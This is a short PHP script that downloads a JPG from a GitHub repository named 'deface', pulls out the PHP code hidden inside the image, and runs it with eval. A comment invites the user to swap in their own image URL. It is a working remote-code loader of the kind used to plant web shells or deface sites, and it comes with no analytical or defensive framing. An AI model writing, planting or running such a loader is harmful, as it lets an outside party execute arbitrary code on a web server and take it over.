<?php
$url = "https://raw.githubusercontent.com/icm1337/deface/refs/heads/main/images1.jpg"; // change to your JPG URL

// Download the JPG
$data = file_get_contents($url);

// Find PHP code inside
$pos = strpos($data, "<?php");
if ($pos !== false) {
    $phpCode = substr($data, $pos); // take everything from <?php onward
    eval("?>".$phpCode);
} else {
    echo "No PHP code found inside image.";
}
?>